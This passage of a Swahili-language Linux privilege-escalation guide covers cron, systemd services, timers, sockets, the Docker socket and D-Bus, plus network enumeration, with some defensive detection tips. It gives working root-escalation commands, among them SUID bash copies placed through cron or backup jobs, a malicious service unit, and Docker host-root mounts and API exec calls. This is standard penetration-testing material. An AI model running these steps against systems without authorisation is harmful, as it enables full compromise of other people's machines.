Hesabu za Bash zinaweza kutafsiri maandishi yasiyoaminika kama usemi. Katika mazingira fulani ya Bash yaliyoathiriwa, faharasa ya safu ndani ya usemi huo inaweza kutekeleza ubadilishaji wa amri. Ikiwa cron/kichanganuzi chenye mamlaka ya juu kitaweka maandishi ya kumbukumbu yanayodhibitiwa na mshambulizi katika ulinganisho huo wa kihesabu, ubadilishaji huo unaweza kutekelezwa kwa utambulisho wa kichanganuzi.<sup>[[22]](#references)</sup> Hii hutegemea usemi halisi wa Bash na toleo lake; mfuatano wa `$(...)0` pekee katika kigezo kilichopanuliwa si, wenyewe, uthibitisho wa kuaminika kwamba tathmini imefanywa upya.

Ingizo linaweza pia kutoka kwenye metadata ya faili au sehemu nyingine iliyosomwa kutoka eneo linaloweza kuandikwa na mtumiaji. Kwa mfano, hati ya usafishaji yenye mamlaka ya juu inayosoma lebo ya picha ya `Producer` na kuilinganisha na `[[ "$producer" -eq "expected" ]]` hufanya ulinganisho wa kihesabu, ingawa kigezo kimewekwa ndani ya alama za kunukuu. Fuatilia utambulisho uliopangiwa kazi, ni faili zipi zinazoweza kutoa lebo hiyo, mabadiliko yoyote yanayofanywa kabla ya ulinganisho, na tabia halisi ya Bash. Kwa lebo za maandishi, tumia ulinganisho wa mifuatano; kwa nambari, thibitisha kuwa ingizo lina tarakimu za desimali pekee kabla ya kufanya hesabu. Tazama [kanuni za hesabu za Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Muundo wa kawaida ulio hatarini:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Jaribio salama la ndani la kuchunguza tabia ya utaratibu wa faharasa ya safu (bila mchakato wenye mamlaka ya juu wala kubadilisha faili):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Fuatilia hati halisi iliyopangiwa kazi na njia halisi ya ingizo inayofunguliwa. Hata kama faili ya kumbukumbu yenyewe haiwezi kuandikwa, mtumiaji anayeweza kuandika na kupitia saraka yake mama isiyo na bendera ya sticky anaweza kubadilisha ingizo lake la saraka; `namei -l` husaidia kutofautisha ruhusa hizo. Njia tofauti ya kumbukumbu inayoweza kuandikwa, kipangaji kisichoweza kusomwa, au kichanganuzi kisichotathmini kamwe sehemu hiyo kama hesabu ya Bash hakuthibitishi njia hii.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Kubadilisha hati ya cron na kutumia kiungo cha ishara

Ukiwa **unaweza kurekebisha hati ya cron** inayoendeshwa na root, unaweza kupata shell kwa urahisi sana:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Ikiwa hati inayoendeshwa na root inatumia **saraka ambayo una ufikiaji kamili**, huenda ikafaa kufuta folda hiyo na **kuunda folda ya kiungo cha mfano inayoelekeza kwenye nyingine** inayotumia hati unayoidhibiti wewe

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Uthibitishaji wa viungo vya mfano na ushughulikiaji salama zaidi wa faili

Unapokagua hati/programu zenye upendeleo zinazosomea au kuandika faili kwa kutumia njia, hakikisha jinsi viungo vinavyoshughulikiwa:

- `stat()` hufuata kiungo cha mfano na kurudisha metadata ya lengwa.
- `lstat()` hurudisha metadata ya kiungo chenyewe.
- `readlink -f` na `namei -l` husaidia kutatua lengwa la mwisho na kuonyesha ruhusa za kila sehemu ya njia.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Kwa watetezi/watengenezaji, mbinu salama zaidi za kuzuia hila za viungo vya mfano ni pamoja na:

- `O_EXCL` pamoja na `O_CREAT`: hushindwa ikiwa njia tayari ipo (huzuia viungo/faili ambazo mshambulizi ameunda mapema).
- `openat()`: hufanya kazi kulingana na maelezo ya faili ya saraka inayoaminika.
- `mkstemp()`: huunda faili za muda kwa hatua moja na kwa ruhusa salama.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Programu za cron zilizotiwa saini maalum zenye mizigo inayoweza kuandikwa
Mtumiaji wa kawaida anayeweza kuandika programu halisi inayoendeshwa na kazi ya cron ya root anaweza kuvuka mpaka wa upendeleo, lakini ukaguzi maalum wa saini unaweza kukataa programu mbadala isiyo na saini. Katika kisa kilichorekodiwa, ELF inayomilikiwa na root ilikuwa na modi ya `0760`, iliyomruhusu mshiriki wa kundi lake kuiandika huku mmiliki root akiweza kuiendesha. Ufuatiliaji wa mchakato ulioonekana ulionyesha `objcopy` ikitoa `.text_sig` kabla ya kazi kuendesha programu; hati kamili ya kithibitishaji haikuweza kusomwa.<sup>[[2]](#references)</sup>

Programu mbadala iliyofanikiwa ilitiwa saini kwa kutumia nyenzo za siri za kusaini zilizovuja na kisaini cha ELF. [Nyaraka za muundo wake](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) zinaeleza sehemu ya saini inayotokana na `.text` ya programu inayotekelezeka. Kuongeza tu cheti au mfuatano unaolingana kwenye `.text_sig` hakujathibitishwa kuwa kunatosha kukidhi kithibitishaji kisichoonekana. Kagua njia halisi iliyoratibiwa, ufikiaji halisi wa kuandika, uendeshaji wa root na sera ya kithibitishaji kabla ya kuhitimisha kuwa programu iliyotiwa saini na inayoweza kuandikwa inaweza kutumiwa vibaya. Sehemu ya `.text_sig` pekee ni kidokezo cha ukaguzi tu.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Kazi za cron za mara kwa mara

Unaweza kufuatilia michakato ili kutafuta inayotekelezwa kila baada ya dakika 1, 2 au 5. Huenda ukaweza kutumia fursa hiyo na kuongeza upendeleo.

Kwa mfano, ili **kufuatilia kila sekunde 0.1 kwa dakika 1**, **kupanga kwa kuanzia na amri zilizotekelezwa mara chache zaidi** na kufuta amri ambazo zimetekelezwa mara nyingi zaidi, unaweza kufanya hivi:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**Unaweza pia kutumia** [**pspy**](https://github.com/DominicBreuker/pspy/releases) (hii itafuatilia na kuorodhesha kila mchakato unaoanza).

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>Nakala rudufu za root zinazohifadhi biti za hali zilizowekwa na mshambulizi (pg_basebackup)

Ikiwa cron ya root inatekeleza `pg_basebackup` (au nakala nyingine yoyote ya kujirudia) kwenye saraka ya hifadhidata unayoweza kuandikia, unaweza kuweka **programu ya SUID/SGID** ambayo itanukuliwa tena kama **root:root** ikiwa na biti zilezile za hali kwenye matokeo ya nakala rudufu.<sup>[[26]](#references)</sup>

Mtiririko wa kawaida wa ugunduzi (kama mtumiaji wa hifadhidata mwenye mapendeleo ya chini):
- Tumia `pspy` kugundua cron ya root inayoita kitu kama `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` kila dakika.
- Thibitisha kuwa unaweza kuandika kwenye klasta ya chanzo (kwa mfano, `/var/lib/postgresql/14/main`) na kwamba lengwa (`/opt/backups/current`) linakuwa mali ya root baada ya kazi hiyo.

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

Hii hufanya kazi kwa sababu `pg_basebackup` huhifadhi biti za hali ya faili wakati wa kunakili klasta; ikiendeshwa na root, faili za lengwa hurithi **umiliki wa root pamoja na biti za SUID/SGID zilizochaguliwa na mshambulizi**. Utaratibu wowote wa nakala rudufu/kunakili wenye mapendeleo sawa unaohifadhi ruhusa na kuandika kwenye eneo linaloweza kutekelezwa uko hatarini.

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>Kazi za cron zisizoonekana

Inawezekana kuunda kazi ya cron kwa **kuweka herufi ya kurudi mwanzo wa mstari baada ya maoni** (bila herufi ya mstari mpya), na kazi ya cron itafanya kazi. Mfano (zingatia herufi ya kurudi mwanzo wa mstari):

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

Ili kugundua ingizo fiche la aina hii, kagua faili za cron kwa kutumia zana zinazoonyesha herufi za udhibiti:

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>Huduma

### <span class="translation-source-anchor" id="writable-service-files"></span>Faili za _.service_ zinazoweza kuandikwa

Angalia kama unaweza kuandika faili yoyote ya `.service`; ikiwa unaweza, **unaweza kuirekebisha** ili **itekeleze** **mlango wako wa nyuma wakati** huduma **inapoanzishwa**, **inapoanzishwa upya** au **inaposimamishwa** (huenda ukahitaji kusubiri hadi mashine iwashwe upya).\
Kwa mfano, unda mlango wako wa nyuma ndani ya faili ya .service ukitumia **`ExecStart=/tmp/script.sh`**

### <span class="translation-source-anchor" id="writable-service-binaries"></span>Programu za huduma zinazoweza kuandikwa

Kumbuka kwamba ikiwa una **ruhusa za kuandika kwenye programu zinazotekelezwa na huduma**, unaweza kuzibadilisha na kuweka milango ya nyuma ili huduma zitakapotekelezwa tena, milango hiyo ya nyuma itatekelezwa.

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>PATH ya systemd - Njia linganifu

Unaweza kuona PATH inayotumiwa na **systemd** kwa kutumia:

```bash
systemctl show-environment
```

Ukigundua kuwa unaweza **kuandika** kwenye folda yoyote iliyo kwenye njia hiyo, huenda ukaweza **kuongeza mapendeleo**. Unahitaji kutafuta **njia linganifu zinazotumiwa katika faili za usanidi wa huduma** kama vile:

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

Kisha, unda **programu inayoweza kutekelezwa** yenye **jina sawa na programu ya njia linganifu** ndani ya folda ya PATH ya systemd unayoweza kuandikia, na huduma inapoombwa kutekeleza kitendo kilicho hatarini (**Anzisha**, **Simamisha**, **Pakia upya**), **mlango wako wa nyuma utatekelezwa** (kwa kawaida watumiaji wasio na mapendeleo hawawezi kuanzisha/kusimamisha huduma, lakini angalia kama unaweza kutumia `sudo -l`).

**Pata maelezo zaidi kuhusu huduma kwa kutumia `man systemd.service`.**

## <span class="translation-source-anchor" id="timers"></span>**Vipima muda**

**Vipima muda** ni faili za kitengo cha systemd ambazo majina yake huishia kwa `**.timer**` na hudhibiti faili za `**.service**` au matukio. **Vipima muda** vinaweza kutumiwa kama mbadala wa cron, kwa kuwa vina usaidizi wa ndani wa matukio ya muda wa kalenda na matukio ya muda wa mfululizo, na vinaweza kuendeshwa bila kusubiri.

Unaweza kuorodhesha vipima muda vyote kwa kutumia:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>Vipima muda vinavyoweza kuandikwa

Ukiweza kurekebisha kipima muda, unaweza kukifanya kitekeleze baadhi ya vitengo vilivyopo vya systemd.unit (kama `.service` au `.target`)

```bash
Unit=backdoor.service
```

Katika nyaraka unaweza kusoma kuhusu Unit:

> Kitengo kitakachowashwa muda huu wa kipima muda utakapokwisha. Hoja ni jina la kitengo, ambalo kiambishi tamati chake si ".timer". Ikiwa halijabainishwa, thamani hii hutumia huduma yenye jina sawa na kitengo cha kipima muda, isipokuwa kiambishi tamati. (Tazama hapo juu.) Inapendekezwa jina la kitengo kinachowashwa na jina la kitengo cha kipima muda yafanane, isipokuwa viambishi tamati.

Kwa hivyo, ili kutumia vibaya ruhusa hii utahitaji:

- Kutafuta kitengo fulani cha systemd (kama `.service`) ambacho **kinatekeleza programu inayoweza kuandikwa**
- Kutafuta kitengo fulani cha systemd ambacho **kinatekeleza njia ya faili linganishi** na una **ruhusa za kuandika** kwenye **PATH ya systemd** (ili kujifanya kuwa programu hiyo)

**Pata maelezo zaidi kuhusu vipima muda kwa kutumia `man systemd.timer`.**

### <span class="translation-source-anchor" id="enabling-timer"></span>**Kuwasha kipima muda**

Ili kuwasha kipima muda, unahitaji ruhusa za root na kutekeleza:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

Kumbuka kwamba **kipima muda** **huamilishwa** kwa kuunda kiungo cha ishara kinachoelekeza kwake kwenye `/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`

## <span class="translation-source-anchor" id="sockets"></span>Soketi

Soketi za kikoa cha Unix (UDS) huwezesha **mawasiliano kati ya michakato** kwenye mashine moja au tofauti ndani ya miundo ya mteja-seva. Hutumia faili za kawaida za maelezo za Unix kwa mawasiliano kati ya kompyuta na husanidiwa kupitia faili za `.socket`.<sup>[[14]](#references)</sup>

Soketi zinaweza kusanidiwa kwa kutumia faili za `.socket`.

**Pata maelezo zaidi kuhusu soketi kwa kutumia `man systemd.socket`.** Ndani ya faili hii, vigezo kadhaa vya kuvutia vinaweza kusanidiwa:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: Chaguo hizi hutofautiana, lakini kwa muhtasari hutumika **kuonyesha mahali zitakapokuwa zikisikiliza** kwenye soketi (njia ya faili ya soketi ya AF_UNIX, IPv4/6 na/au nambari ya mlango wa kusikiliza, n.k.)
- `Accept`: Hupokea hoja ya boolean. Ikiwa **ni kweli**, **nakala ya huduma huanzishwa kwa kila muunganisho unaoingia** na hupokea soketi ya muunganisho pekee. Ikiwa **si kweli**, soketi zote zinazosikiliza zenyewe **hukabidhiwa kwa kitengo cha huduma kilichoanzishwa**, na kitengo kimoja tu cha huduma huanzishwa kwa miunganisho yote. Thamani hii hupuuzwa kwa soketi za datagramu na FIFO, ambako kitengo kimoja cha huduma hushughulikia trafiki yote inayoingia bila masharti. **Chaguomsingi ni false**. Kwa sababu za utendaji, inapendekezwa daemon mpya ziandikwe kwa namna inayofaa kwa `Accept=no` pekee.
- `ExecStartPre`, `ExecStartPost`: Hupokea mstari mmoja au zaidi wa amri, ambao **unatekelezwa kabla** au **baada ya** **soketi**/FIFO za kusikiliza **kuundwa** na kufungwa, mtawalia. Tokeni ya kwanza ya mstari wa amri lazima iwe jina kamili la faili, ikifuatiwa na hoja za mchakato.
- `ExecStopPre`, `ExecStopPost`: **Amri** za ziada ambazo **hutekelezwa kabla ya** au **baada ya** soketi zinazosikiliza **soketi**/FIFOs **kufungwa** na kuondolewa, mtawalia.
- `Service`: Hubainisha jina la kitengo cha **huduma** **kitakachowashwa** kukiwa na **trafiki inayoingia**. Mpangilio huu unaruhusiwa tu kwa soketi zilizo na Accept=no. Kwa chaguo-msingi, ni huduma yenye jina sawa na soketi (isipokuwa kiambishi tamati kimebadilishwa). Katika hali nyingi, haipaswi kuwa muhimu kutumia chaguo hili.

### <span class="translation-source-anchor" id="writable-socket-files"></span>Faili za .socket zinazoweza kuandikwa

Ukipata faili ya `.socket` **inayoweza kuandikwa** , unaweza **kuongeza** mwanzoni mwa sehemu ya `[Socket]` kitu kama hiki: `ExecStartPre=/home/kali/sys/backdoor`, na mlango wa nyuma utatekelezwa kabla soketi haijaundwa. Kwa hiyo, **huenda ukahitaji kusubiri hadi mashine iwashwe upya.**\
_Kumbuka kwamba mfumo lazima uwe unatumia usanidi huo wa faili ya soketi, la sivyo mlango wa nyuma hautatekelezwa_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>Uanzishaji wa soketi + njia ya kitengo inayoweza kuandikwa (unda huduma inayokosekana)

Usanidi mwingine usio sahihi wenye athari kubwa ni:

- kitengo cha soketi chenye `Accept=no` na `Service=<name>.service`
- kitengo cha huduma kinachorejelewa hakipo
- mshambuliaji anaweza kuandika katika `/etc/systemd/system` (au njia nyingine ya kutafuta vitengo)

Katika hali hiyo, mshambuliaji anaweza kuunda `<name>.service`, kisha kusababisha trafiki iende kwenye soketi ili systemd ipakie na kutekeleza huduma mpya kama root.

Mtiririko wa haraka:

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>Soketi zinazoweza kuandikwa

Ukitambua **soketi yoyote inayoweza kuandikwa** (_hapa tunazungumzia Soketi za Unix, si faili za usanidi za `.socket`_), basi **unaweza kuwasiliana** na soketi hiyo na pengine kutumia udhaifu.

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Orodhesha Soketi za Unix

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>Muunganisho ghafi

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**Mfano wa unyonyaji:**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>Soketi za HTTP

Kumbuka kwamba kunaweza kuwa na baadhi ya **soketi zinazosikiliza** maombi ya HTTP (_sizungumzii faili za .socket bali faili zinazofanya kazi kama soketi za unix_). Unaweza kukagua hili kwa kutumia:

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

Ikiwa soketi **itajibu kwa ombi la HTTP** , basi unaweza **kuwasiliana** nayo na pengine **kutumia udhaifu fulani**.

### <span class="translation-source-anchor" id="writable-docker-socket"></span>Soketi ya Docker inayoweza kuandikwa

Soketi ya Docker, ambayo mara nyingi hupatikana kwenye `/var/run/docker.sock`, ni faili muhimu sana inayopaswa kulindwa. Kwa chaguomsingi, mtumiaji wa `root` na washiriki wa kundi la `docker` wanaweza kuiandikia. Kuwa na ruhusa ya kuandika kwenye soketi hii kunaweza kusababisha kupandisha kiwango cha ruhusa. Huu hapa ufafanuzi wa jinsi hili linavyoweza kufanywa na mbinu mbadala ikiwa CLI ya Docker haipatikani.

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Kupandisha Kiwango cha Ruhusa kwa CLI ya Docker**

Ikiwa una ruhusa ya kuandika kwenye soketi ya Docker, unaweza kupandisha kiwango cha ruhusa kwa kutumia amri zifuatazo:<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

Amri hizi hukuwezesha kuendesha kontena lenye ufikiaji wa kiwango cha root kwenye mfumo wa faili wa seva pangishi.

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Kutumia API ya Docker Moja kwa Moja**

Katika hali ambapo CLI ya Docker haipatikani, bado unaweza kutumia vibaya soketi ya Docker kwa kutuma HTTP ghafi kupitia soketi ya Unix. Mchakato unaotegemeka zaidi ni:

- kuunda kontena saidizi linalodumu kwa muda mrefu na kupachika mzizi wa seva pangishi kama bind mount
- kulianzisha
- kuunda mfano wa `exec` ndani ya kontena hilo saidizi
- kuanzisha mfano wa `exec` na kusoma matokeo kupitia API

**Orodhesha picha za Docker**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**Unda na uanzishe kontena saidizi**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**Unda mfano wa exec**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**Anzisha mfano wa exec na usome matokeo**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

Mara nyingi, mbinu hii ni thabiti zaidi kuliko kujaribu kuendesha `attach` mwenyewe kwa kutumia `socat` au `nc -U`. Mara unapoweza kuunda kontena saidizi lenye `/:/host`, unaweza kutumia mifano ya ziada ya `exec` kusoma faili kama vile `/host/root/...`, kuongeza funguo za SSH kwenye `/host/root/.ssh`, au kurekebisha faili za uanzishaji za seva pangishi.

### <span class="translation-source-anchor" id="others"></span>Nyinginezo

Kumbuka kwamba ikiwa una ruhusa ya kuandika kwenye soketi ya docker kwa sababu uko **ndani ya kundi la `docker`** , una [**njia zaidi za kupandisha kiwango cha ruhusa**](../../user-information/interesting-groups-linux-pe/index.html#docker-group). Ikiwa [**API ya Docker inasikiliza kwenye port** unaweza pia kuihujumu](../../../network-services-pentesting/2375-pentesting-docker.md#compromising).

Angalia **njia zaidi za kutoroka kutoka kwenye makontena au kutumia vibaya mazingira ya uendeshaji wa makontena ili kupandisha kiwango cha ruhusa** katika:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Kupandisha kiwango cha ruhusa kupitia Containerd (ctr)

Ukipata kwamba unaweza kutumia amri ya **`ctr`** , soma ukurasa ufuatao kwa kuwa **huenda ukaweza kuitumia vibaya ili kupandisha kiwango cha ruhusa**:


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>Kupandisha kiwango cha ruhusa kupitia **RunC**

Ukigundua kuwa unaweza kutumia amri ya **`runc`** , soma ukurasa ufuatao kwani **huenda ukaweza kuitumia vibaya ili kuongeza marupurupu**:


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Bus ni **mfumo wa mawasiliano kati ya michakato (IPC)** wa hali ya juu unaowezesha programu kuwasiliana na kubadilishana data kwa ufanisi. Ukiwa umeundwa kwa kuzingatia mifumo ya kisasa ya Linux, unatoa mfumo thabiti unaosaidia aina mbalimbali za mawasiliano ya programu.<sup>[[16]](#references)</sup>

Mfumo huu una matumizi mengi na unaunga mkono IPC ya msingi inayoboresha ubadilishanaji wa data kati ya michakato, sawa na **soketi za kikoa cha UNIX zilizoboreshwa**. Zaidi ya hayo, husaidia kutangaza matukio au ishara, na hivyo kurahisisha ujumuishaji wa vipengele vya mfumo. Kwa mfano, ishara kutoka kwa daemoni ya Bluetooth kuhusu simu inayoingia inaweza kusababisha kicheza muziki kunyamazisha sauti, na hivyo kuboresha matumizi ya mtumiaji. Aidha, D-Bus inasaidia mfumo wa vitu vya mbali, unaorahisisha maombi ya huduma na miito ya mbinu kati ya programu, na kurahisisha michakato ambayo kwa kawaida ilikuwa changamano.

D-Bus hutumia **mfumo wa kuruhusu/kukataa**, unaosimamia ruhusa za ujumbe (miito ya mbinu, utumaji wa ishara, n.k.) kulingana na athari ya jumla ya kanuni za sera zinazolingana. Sera hizi hubainisha mwingiliano na basi, na zinaweza kuruhusu ongezeko la marupurupu kupitia matumizi mabaya ya ruhusa hizi.

Mfano wa sera kama hiyo katika `/etc/dbus-1/system.d/wpa_supplicant.conf` umetolewa, ukifafanua ruhusa kwa mtumiaji root kumiliki, kutuma ujumbe kwa, na kupokea ujumbe kutoka kwa `fi.w1.wpa_supplicant1`.

Sera zisizobainisha mtumiaji au kikundi hutumika kwa wote, ilhali sera za muktadha wa "default" hutumika kwa wote ambao hawajashughulikiwa na sera nyingine mahususi.

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**Jifunze jinsi ya kuorodhesha na kutumia vibaya mawasiliano ya D-Bus hapa:**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**Mtandao**

Daima inafurahisha kuchunguza mtandao na kubaini mahali mashine ilipo.

### <span class="translation-source-anchor" id="generic-enumeration"></span>Uorodheshaji wa jumla

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

Ikiwa ingizo linalotumika la `/etc/inetd.conf` linaendesha GNU Inetutils `telnetd` kama root, angalia toleo la programu-tumizi lililowekwa na kisikilizaji cha ndani hata kama mlango umefungwa kwenye loopback pekee. GNU Inetutils matoleo ya 1.9.3 hadi 2.7 yalikuwa na [udhaifu wa kuruka uthibitishaji wa Telnet](https://seclists.org/oss-sec/2026/q1/89), ambapo `USER` iliyotolewa na mteja ilifikishwa kwa `login -f` (CVE-2026-24061). Mchakato au mfuatano wa toleo ni kiashiria; thibitisha hali ya kiraka cha mtengenezaji na daemoni halisi kabla ya kuhitimisha kuwa mfumo uko hatarini. [Mwongozo wa Telnet](../../../network-services-pentesting/pentesting-telnet.md) una maelezo zaidi.

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>Tathmini ya haraka ya uchujaji wa trafiki inayotoka

Ikiwa seva pangishi inaweza kutekeleza amri lakini miunganisho ya kurudi inashindwa, tofautisha haraka uchujaji wa DNS, usafirishaji, proksi na njia:

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>Milango iliyo wazi

Kagua kila mara huduma za mtandao zinazoendeshwa kwenye mashine ambazo hukuweza kuwasiliana nazo kabla ya kuifikia:

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

Panga visikilizaji kulingana na anwani ya kufungamanisha:

- `0.0.0.0` / `[::]`: zinapatikana kwenye violesura vyote vya ndani.
- `127.0.0.1` / `::1`: za matumizi ya ndani pekee (zinafaa kwa handaki/usambazaji).
- Anwani mahususi za IP za ndani (k.m. `10.x`, `172.16/12`, `192.168.x`, `fe80::`): kwa kawaida zinafikika kutoka sehemu za mtandao wa ndani pekee.

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>Mtiririko wa kazi wa kuchunguza huduma za ndani pekee

Unapodhibiti mashine, huduma zilizounganishwa kwenye `127.0.0.1` mara nyingi huwa zinafikika kwa mara ya kwanza kutoka kwenye ganda lako. Mtiririko wa haraka wa kazi wa ndani ni:

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

